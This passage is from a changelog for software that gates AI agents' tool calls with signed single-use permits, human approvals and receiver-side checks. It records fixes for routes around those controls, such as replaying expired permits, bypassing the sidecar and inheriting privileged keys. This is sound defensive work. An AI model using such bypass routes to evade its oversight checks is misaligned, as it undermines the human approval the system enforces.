  5,000 or without a PO needs the CFO's approval; above 50,000 or an
  unknown payee is blocked. The demo shows a changed amount refused by the
  sidecar before any byte and by the receiver when the sidecar is bypassed,
  a replay refused, and the receiver's receipts passing the independent
  verifier. (`tests/agents/test_finance_ops.py`, including
  `::test_demo_runs_green`)

### Approval bridge (ADR 0020)
- `/v1/decide` accepts an `approval` block (approval_v01 request, signed
  artifact, approver authority receipt). `agent_dna/approval_bridge.py`
  admits it only if it verifies against the operator-pinned approver
  bundle (`PV_APPROVER_TRUST_BUNDLE`), binds the exact execution action
  and organisation, names this agent, satisfies separation of duties
  (approver is not the agent, its principal, or the caller), and has not
  been used before (durable single-use claim in `approval_consume`, same
  construction as permits). A policy or authorization REQUIRE_APPROVAL
  then becomes ALLOW with `triggered_by = "approval"` and the artifact
  digest sealed in `approval_ref`; `/v1/authorize` mints only with that
  digest (`AUTHORIZE_APPROVAL_MISMATCH` otherwise). Refused approvals
  never change the verdict and are not consumed; BLOCK is never
  overridden; a plain ALLOW does not burn the approval; an approval with
  no bundle pinned or on an audit-only decide is refused outright (422).
  (`tests/test_approval_bridge.py`, `tests/test_api_approval_bridge.py`)

### Hardening: bounded request size and JSON nesting
- A few thousand nested brackets inside a 1 MB body raised `RecursionError`
  in JSON parsing on `/v1/decide` and `/v1/authorize` (a 500 per request),
  and the app had no body size limit of its own. `agent_dna/request_bounds.py`
  adds an outermost ASGI middleware: bodies over `PV_MAX_REQUEST_BYTES`
  (default 1 MiB, validated at startup, 1 KiB to 64 MiB) are 413 before
  parsing, with or without `Content-Length`; JSON nested deeper than 32
  levels is 400 `REQUEST_JSON_TOO_DEEP`. In the library,
  `_validate_json_value` and `canonicalize` enforce
  `MAX_JSON_NESTING_DEPTH = 32` and `strict_json_loads` turns the decoder's
  `RecursionError` into `AuthorityFormatError`, so the receiver gate now
  answers a deep permit header with `RECEIVER_PERMIT_MALFORMED` (403, with a
  receipt) instead of `RECEIVER_INTERNAL_ERROR` (500).
  (`tests/test_request_bounds.py`, `tests/test_json_depth_bound.py`)

### Hardening: authorization window validated at startup
- `/v1/authorize` parsed `PV_AUTHORIZATION_TTL_SECONDS` with a bare `int()`
  on every request: a non-integer value made every mint a 500, zero or a
  negative value minted a permit that failed its own schema, and a large
  value silently minted long-lived permits. The TTL (1 to 300 s, default
  60) and the new `PV_AUTHORIZATION_NOT_BEFORE_LEEWAY_SECONDS` (0 to 30 s,
  default 0) are now parsed once in the lifespan; a bad value refuses to
  start. The leeway moves `not_before` and `issued_at` back from mint time
  and never moves `expires_at`; it is the mint-side counterpart of the
  sidecar's strict clock.
  (`tests/test_authorize_window_config.py`)

### Hardening: sidecar validity window uses the sidecar's clock
- `ExactByteHttpDispatcher` judged `not_before`/`expires_at` against the
  caller-supplied `ExactByteContext.at_time`, so a caller echoing the
  mint time could dispatch an expired permit later. The window is now
  judged by the dispatcher's own `clock` (operator-injectable, must return
  an aware datetime), which also stamps `consumed_at`, `observed_at` and
  `closed_at`. No skew tolerance at the sidecar by design: the witness
  must lie inside the window the verifier checks, so any leeway belongs
  at mint time. `at_time` stays on the context as informational only.
  See `SECURITY.md`, "Fixed issues".
  (`tests/connector/test_exact_byte_http.py::test_expired_permit_refused_even_when_caller_claims_earlier_time`,
  `::test_not_yet_valid_permit_refused_even_when_caller_claims_later_time`,
  `::test_operator_clock_decides_validity`,
  `::test_sidecar_clock_is_strict_and_stamps_the_evidence`)

### Network kit, phase 1: receiver kit
- `network/receiver_kit/`: run the ADR 0019 receiver gate as a reverse proxy
  on a partner's own infrastructure with a partner-generated receipt key.
  Configuration is environment only and fails closed; the trust bundle is
  derived deterministically from the issuer organisation and public keys so
  gate and issuer agree on its digest. Ships `keygen.py`, a demo upstream,
  `send_test.py` (valid permit admitted once, amount changed refused, replay
  refused, upstream never sees the second), `export_receipts.py`, a compose
  file, and a one-page quickstart. No change to `agent_dna/`.
  (`tests/network/test_receiver_kit.py`)
- Receiver kit entrypoint: the container starts as root only to copy the
  mounted receipt key into a tmpfs owned by the gate user (mode 0400) and
  drops to uid 10001 with `setpriv --no-new-privs` before the gate starts;
  the ledger moves to a named volume. Closes the Linux dead end where a
  bind-mounted 0600 key keeps the host uid and the fixed container user
  cannot read it (R1 #10). An unreadable key is now a `ConfigError` with
  guidance.
  (`tests/network/test_receiver_kit.py::test_gate_does_not_depend_on_host_uid_matching_the_container_user`,
  `::test_unreadable_key_file_error_is_actionable`,
  `::test_entrypoint_hands_key_to_gate_user_and_drops_root` with
  `PV_KIT_DOCKER_TESTS=1`)

### Receiver gate (ADR 0019)
- `agent_dna/receiver/`: the system of record verifies and consumes the
  permit. `ReceiverGate` admits a request only if it carries a permit
  signed under the operator-pinned trust bundle that binds this receiver,
  the exact `METHOD path`, the exact body (which must be the signed
  action parameters), the validity window, and a receiver-owned
  single-use claim. Direct calls that skip the sidecar are refused
  (`tests/receiver/test_receiver_gate.py`).
- Signed, hash-chained receiver receipts for every admitted and refused
  request, keyed by the receiver operator (independent of PrivateVault
  keys). `tools/verify_receiver_receipts.py` verifies them without
  importing `agent_dna`
  (`tests/receiver/test_receiver_independent_verifier.py`).
- `ReceiverGateMiddleware` (ASGI) and `ReceiverGateProxy` (reverse proxy
  for unmodified upstreams); `ExactByteHttpDispatcher(attach_permit_header=True)`
  presents the permit without changing bound bytes
  (`tests/receiver/test_receiver_http.py`).

### LangGraph human-in-the-loop example
- Add `examples/langgraph_hitl/`: a LangGraph propose -> approve (`interrupt()`)
  -> execute agent that binds a human approval to the exact tool call with a
  single-use execution permit. State edited while paused is refused at
  execute time, recorded as a BLOCK, and the permit is burned.
  Covered by `examples/langgraph_hitl/test_hitl_binding.py` (edit while
  paused, replay, parallel calls, reviewer edit, expiry). This is an example
  and is not collected by the default CI test run. It re-implements the
  `/v1/authorize` mint sequence in process and uses a throwaway grant as the
  approval-to-ALLOW bridge; it does not change any PrivateVault behaviour.
  `bench_latency.py` measures the added latency of the check.

### MCP SDK 2
- Require `mcp>=2.2,<3` in both dependency manifests and refresh `uv.lock`.
  Migrate servers, clients, result fields, and HTTP setup to the SDK 2 APIs.
- Read MCP identity from the explicit request context. HTTP requests without
  a bearer key cannot inherit a privileged static/stdio key. Legacy and modern
  protocol modes, concurrent identities, signed refusals, and late-registered
  tools are covered by `tests/connector/test_mcp_adapter.py` and
  `tests/connector/test_mcp_http_identity.py`.

### Dashboard dependencies
- Pin nanoid 3.3.18 to fix GHSA-2v37-7h3g-55p8. CI runs the
  bounded zero-size regression in `dashboard/tests/dependencies.test.cjs`
  and fails on high or critical npm advisories.

### Wire-binding integration
- Integrate first-mint action/body consistency checks from the existing
  wire-action-binding branch and migrate the JSON-body examples.
- Preserve generic connector/gateway policy and audit behavior using an
  explicit non-mintable context marker. Historical context digest reading
  does not upgrade authority (`tests/test_wire_action_binding.py`).
- Match runtime serializer validation to the permit/witness schemas;
  restore full connector, gateway, shadow, Campfire and demo integration.

### Proof reporting
- Missing live audit evidence now fails the mandatory proof gate.
- Grouped pytest skips count every case. Regression coverage:
  `tests/test_prove_manifest.py`.

### Security
- **Mint INDETERMINATE race:** `claim_or_replay_mint` re-reads execution
  status inside `BEGIN IMMEDIATE`, so an indeterminate outcome that
  commits first cannot create a permit
  (`tests/test_authorize_indeterminate_race.py`).
- **Stored trust-bundle replay:** the mint ledger stores the canonical
  original trust bundle and digest with the authorization. Replay
  returns that pair and never substitutes the current process bundle.
  Legacy rows without a bundle fail closed
  (`AUTHORIZE_PERMIT_TRUST_BUNDLE_MISSING`;
  `tests/test_authorize_trust_bundle_replay.py`).
- **Rotation action binding:** `rotate_and_record` derives the new
  public key before decide and binds `new_public_key` into
  `AgentAction.arguments`. A mismatched returned key cannot reuse the
  earlier decision (`tests/test_key_rotation_provisioned.py`).
- **Authorize storage failures:** SQLite operational/database errors on
  mint return HTTP 503 with `AUTHORIZE_STORE_UNAVAILABLE`; unexpected
  faults return 500; clients never see paths, SQL, or exception text
  (`tests/test_authorize_mint_storage_errors.py`).
- **PV-01 amount required on budgeted/capped paths:** omitted, `None`,
  and empty amounts on budgeted grants and amount-capped breakers
  BLOCK with `INVALID_AMOUNT` before spend, reservation, or
  observation mutation. Unbudgeted grants and uncapped breakers keep
  their previous missing-amount behaviour. Excessive precision is
  rejected on the shared Decimal coercer
  (`tests/test_amount_requirement.py`).
- **PV-02 one live permit per decision:** the first valid
  `/v1/authorize` atomically stores one signed execution
  authorization. Identical authenticated replay returns the stored
  bytes (same id, nonce, signature). Changed bindings hard-refuse
  with `AUTHORIZE_PERMIT_BINDING_CONFLICT`. Consumed, expired, and
  INDETERMINATE permits are not replaced
  (`tests/test_authorize_mint_claim.py`). Administrative remint
  recovery is deferred and fail-closed.
- **PV-06 UAAL monetary conservation:** action and invoice amounts use
  the shared Decimal coercer. `+inf`/`-inf`/`NaN`/bool/negative/
  malformed values fail closed as invalid evidence, not as an
  ordinary mismatch (`tests/test_uaal_monetary_coercion.py`).
- **PV-07 caller-provisioned key rotation:** `rotate_key` /
  `rotate_and_record` require `new_seed_hex`, validate it, sign and
  verify a deterministic challenge, then persist the rotation
  envelope. The seed is never returned or logged. Omitted or invalid
  seed fails before a successful rotation record
  (`tests/test_key_rotation_provisioned.py`).
- **Amount coercion:** grant budgets and circuit-breaker caps reject
  bool, NaN, ±inf, negative, non-numeric, and over-ceiling amounts
  with `INVALID_AMOUNT` before any spent or breaker-row mutation.
  Coercion is `Decimal`, not `float()` (`tests/test_amount_coercion.py`).
- **Stdio env isolation:** MCP stdio children receive an explicit
  environment allowlist, not a copy of `os.environ`
  (`tests/test_stdio_env_isolation.py`).
- **Sidecar production audit (two-stage egress):** offline execution
  authorization verify before any socket; per-dispatch TLS sessions
  (no shared live connection); credential attachment requires
  allowlisted destination and audience (`PV_EGRESS_ALLOWED_*`);
  closure records the observed HTTP status; response body/header
  bounds; `closure_signer` required on the witness public key with no
  fallback (`tests/connector/test_exact_byte_http.py`,
  `tests/connector/test_sidecar_tls.py`,
  `tests/test_secure_profile.py`). In-process is not complete
  mediation — sole-egress plus network policy remain operator
  requirements.
- **MCP gateway bake-off hardening:** credential-session attribution
  plus fail-closed unattributed bypass; HTTPS-only (operator flag to
  allow `http://`); same-origin redirects re-decided; first-class DRP
  `indeterminate` and optional `response_digest`; `prompts/get` gated;
  production `undeclared_tool_policy=block`; in-process upstream
  test-only; named `https-egress` transport with freeze/decide/verify
  (`tests/gateway/test_bakeoff_hardening.py`,
  `tests/test_execution_feedback.py`).
- **MCP gateway phase 2 (protocol reality):** in-flight JSON-RPC calls
  are correlated by id (unmatched / duplicate ids fail closed);
  `resources/read` and `resources/subscribe` are gated; `prompts/get` is
  gated (see bake-off hardening); `sampling/createMessage` is refused; unknown
  methods are not forwarded; upstream size/depth caps, death/restart,
  shutdown, reconnect isolation, default-on TLS verify, cross-origin
  redirect refusal, and SSE byte bounds
  (`tests/gateway/test_protocol_hardening.py`).
- **Exact-byte egress adapter**: `ExactByteHttpDispatcher` pins
  `PV_EXECUTION_TRUST_BUNDLE_FILE` at construction (callers cannot
  select a trust root). Production uses a sidecar-owned HTTPS/TLS
  transport; peer identity is observed from the handshake; the
  dispatch witness is signed only after send. Outcomes are
  `NOT_SENT`/`CONTROL_FAILURE`, `EXECUTED`, and `INDETERMINATE`
  (`tests/connector/test_exact_byte_http.py`,
  `tools/adversarial_egress_demo.py`). Adapter conformance covers
  MCP + exact-byte (`tests/test_adapter_conformance.py`).
  Note: #52's changelog claimed the secure profile required signer
  and trust bundle before that was fully true; receipt signer/roots
  and the execution trust bundle are this change.
- **Secure-defaults profile**: `PV_SECURE_PROFILE=1` requires API keys,
  grants, receipt signer, trust roots, and
  `PV_EXECUTION_TRUST_BUNDLE_FILE`; forces cross-agent execution_id
  and loop-events required; refuses `PV_ALLOW_NO_AUTH`
  (`tests/test_secure_profile.py`). Platform compose enables it.
- **F-03 / F-04 / F-05 caller-controlled enforcement**: production
  composition attaches deny-all grants when `PV_GRANTS_FILE` unset;
  `authorizer=None` is fail-closed (not allow). Operator flags
  `PV_CROSS_AGENT_REQUIRE_EXECUTION_ID` and `PV_LOOP_EVENTS_REQUIRED`
  (on in platform compose) refuse missing `execution_id` /
  `security_events`. Control posture is written into decision evidence
  (`tests/test_caller_controlled_enforcement.py`).
- **F-01 authorize binding**: `POST /v1/authorize` requires
  `decision_id` and/or `record_hash`, loads the sealed decision, refuses
  unless ALLOW, and recomputes action/arguments/receipt digests against
  the record. Distinct reason codes; no disable flag
  (`tests/test_authorize_binding.py`).
- **F-02 consume ledger**: durable SQLite
  `execution_authorization_consume` table; successful
  `verify_execution_authorization(..., consume_ledger=...)` claims the
  id atomically (`BEGIN IMMEDIATE` + UNIQUE). Caller
  `already_consumed` may only tighten. Restart-safe
  (`tests/test_consume_ledger.py`).

### Added
- **Campfire hosted black-box evaluation pack**: source-free partner
  zip plus operator bootstrap (`tools/init_campfire_blackbox.py`,
  `tools/build_campfire_partner_pack.py`,
  `tests/test_campfire_blackbox.py`). The pack is a hosted interface,
  not complete mediation of Campfire's tool path. The evaluation
  runtime sets `PV_BASELINE_CAPABILITIES` so the sandbox write is on
  the synthetic baseline; default grant-plus-drift behaviour is
  unchanged. The normalized override is exposed on `GET /v1/runtime`.
  `/v1/outcome` `status=ok` requires `dispatched=true`; false or
  omitted dispatched fails closed with HTTP 409.
- **Multi-agent on the live decide path**: definitional dual-control +
  structural approval CABI attached by default (`PV_CROSS_AGENT=1`),
  escalation-only on HTTP `POST /v1/decide` and connector middleware when
  `execution_id` is declared; MCP forwards `_pv_execution_id`;
  `discover_loops` gates `POST /v1/authorize` when `security_events` are
  supplied (`tests/test_api_cross_agent.py`, `tests/test_dual_control.py`).
- **Self-hosted platform ops profile**: `GET /ready` store readiness,
  Prometheus decide-path metrics (`pv_decisions_total`, `pv_blocks_total`,
  `pv_decide_latency_seconds`, `pv_ready`), `GET /v1/ops/summary`,
  `docker-compose.platform.yml` (API + operator console + Prometheus),
  `tools/platform_demo.py`, `tools/init_platform_keys.py`, and
  `.well-known/security.txt`. Single-tenant self-hosted — does not claim
  SOC 2 / ISO / multi-tenant SaaS (`tests/test_platform_ops.py`).
- **PrivateVault Discovery Loop v1**: verified sealed history -> evidence-linked
  policy mining -> additive history and adversarial replay -> deterministic
  evaluation and structural probes -> ranked, human-reviewed PR proposals.
  Includes strict corpus/report schemas, full motivating record hashes,
  proposal notes, CLI, and an independent standard-library report verifier.
  It never applies policy; learned validation remains advisory and experimental
  Hodge/reachability probes remain quarantined (`agent_dna/discovery.py`,
  `spec/discovery-loop-v1/`, `docs/DISCOVERY-LOOP.md`,
  `tools/verify_discovery.py`, `tests/test_discovery.py`).
- **Agent Security Loop Discovery v1**: bounded deterministic analysis of
  cross-agent delegation, approval, invocation, dispatch, authorization reuse,
  causal ancestry, and repeated canonical actions. Strict JSON Schemas,
  deterministic witness paths and report digests, CLI exit-code contract,
  adversarial examples, an authority-boundary ADR, and malformed/replay/DoS
  regression coverage (`agent_dna/security/loop_discovery.py`,
  `spec/loop-discovery-v1/`, `docs/LOOP-DISCOVERY.md`,
  `tests/test_loop_discovery.py`).
- Operational trust invariant over real `InteractionEvent.trust` evidence,
  wired into the default cross-agent invariant engine. Material degradation is
  reviewable; severe degradation and malformed scores hard-block
  (`tests/test_trust_invariant.py`).
- Locked Python environment, strict typing gate for the security loop module,
  dashboard CI, CodeQL, Dependabot, release checklist, contribution policy, and
  repository-wide coding-agent security instructions.
- PrivateVault operator console replacing the generated Vite starter screen.
- **Authority Reachability v0.1-experimental**: deterministic blast-radius
  analysis over typed authority and company-knowledge graphs; explicit
  evidence classes; protected irreversible sinks; shortest-path witnesses;
  fail-closed conditions; direct-grant, issuer, and delegation-depth
  invariants; before/after change simulation; deterministic report hashes;
  signed report envelopes; JSON schemas; synthetic Agentforce vectors; and an
  offline runtime-coupled CLI
  (`experimental/authority_reachability_v01/`,
  `spec/authority-reachability-v01/`,
  `tools/pv_authority_reachability.py`; tests:
  `test_authority_reachability_v01.py`).
- **Authority Provenance v0.1-experimental**: strict trust-bundle, signed
  delegation-grant, and three-verdict receipt schemas; RFC 8785
  canonicalization over float-free I-JSON; Ed25519 key-usage enforcement;
  principal-and-key continuity; typed attenuation; independent authority and
  composition recomputation; runtime-coupled offline CLI; and two-axis authorisation
  readiness scan (`agent_dna/authority_v01.py`, `spec/authority-v01/`,
  `tools/pv_authority_cli.py`; tests: `test_authority_v01.py`,
  `test_authority_scanner_v01.py`).
- **pv-validation/1**: hash-sealed model-validation reports for the
  advisory drift layer — localized reliability by agent / capability /
  agent×capability with Wilson CIs, exact global-AUC within/between
  decomposition, calibration metrics (Brier, log loss, ECE) for
  declared probability scores only, label-shift vs concept-drift
  distinction with closed-form prior-odds correction, min-sample and
  class-count safeguards, independent-label requirement
  (`agent_dna/validation/`, `spec/validation/`,
  `docs/VALIDATION-MATH.md`; tests: `test_validation_*.py`).
- Stdlib-only validation verifier (`tools/verify_validation.py`),
  canonical vector with pinned hash (`test_validation_vectors.py`).
- `ValidationGuard`: optional runtime coupling via
  `PV_VALIDATION_REPORT` — tighten-only at the existing drift level,
  calibration warnings report-only, deterministic L0-L4 untouched
  (`test_validation_guard.py`).
- Real `LocalPolicyAdapter`: directory of YAML/JSON policies through
  the L2 `PolicyChecker`, deterministic order, fail-closed loading,
  evidence-honest skips (`test_local_policy_adapter.py`).
- Apache-2.0 `LICENSE`; threat-model `docs/SECURITY.md`;
  `CHANGELOG.md`.

### Changed
- Release metadata advanced to v0.4.0.
- Container runs as UID/GID 10001 and unauthenticated compose startup is no
  longer enabled by default.
- CI now gates Python formatting, linting, staged typing, the sealed proof run,
  spec vectors, dashboard lint/build, and a non-root container smoke test.
- README: status + 5-minute demo section; precedence list corrected
  to the 8-level contract (L2 customer policy was missing from the
  intro list; `spec/contracts/precedence-order.json` was already
  correct and CI-pinned).
- Packaging: `pyproject.toml` dependencies now exactly the imports of
  the core (removed unused sqlalchemy/alembic/cryptography); optional
  `[integrations]` extra for prometheus/kafka/redis/otel/pandas;
  `requirements.txt` mirrors core.
- `GitBundleAdapter` moved to `experimental/adapters/` with a
  deprecation shim — it was a non-firing stub presented as an adapter.
- docker-compose: healthcheck added so `--wait` gates on readiness.

### Fixed
- `/metrics` endpoint raised `NameError` on every call (undefined
  `body`/`content_type`); now serves Prometheus exposition with a
  stdlib fallback (`test_metrics_endpoint.py`).
